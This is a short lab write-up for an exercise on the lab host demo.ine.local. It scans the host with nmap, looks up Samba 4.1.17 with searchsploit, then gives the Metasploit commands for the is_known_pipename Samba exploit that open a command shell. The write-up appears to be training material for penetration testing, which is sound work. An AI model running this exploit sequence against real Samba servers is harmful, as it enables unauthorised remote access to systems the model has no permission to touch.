# Vulnerable File Sharing Service

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine will be accessible at **demo.ine.local**.

Your task is to fingerprint the application using command line tools available on the Kali terminal and then exploit the application using the appropriate Metasploit module. Get a shell on the target!

**Objective:** Get a shell on the target by exploiting a file-sharing service.

## Tools

* Nmap
* Metasploit Framework

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (57).png" alt=""><figcaption></figcaption></figure>

```sh
searchsploit Samba 4.1.17
```

<figure><img src="../../../../.gitbook/assets/image (58).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
use exploit/linux/samba/is_known_pipename
set rhosts demo.ine.local
set payload payload/cmd/unix/interact
run

```

<figure><img src="../../../../.gitbook/assets/image (59).png" alt=""><figcaption></figcaption></figure>
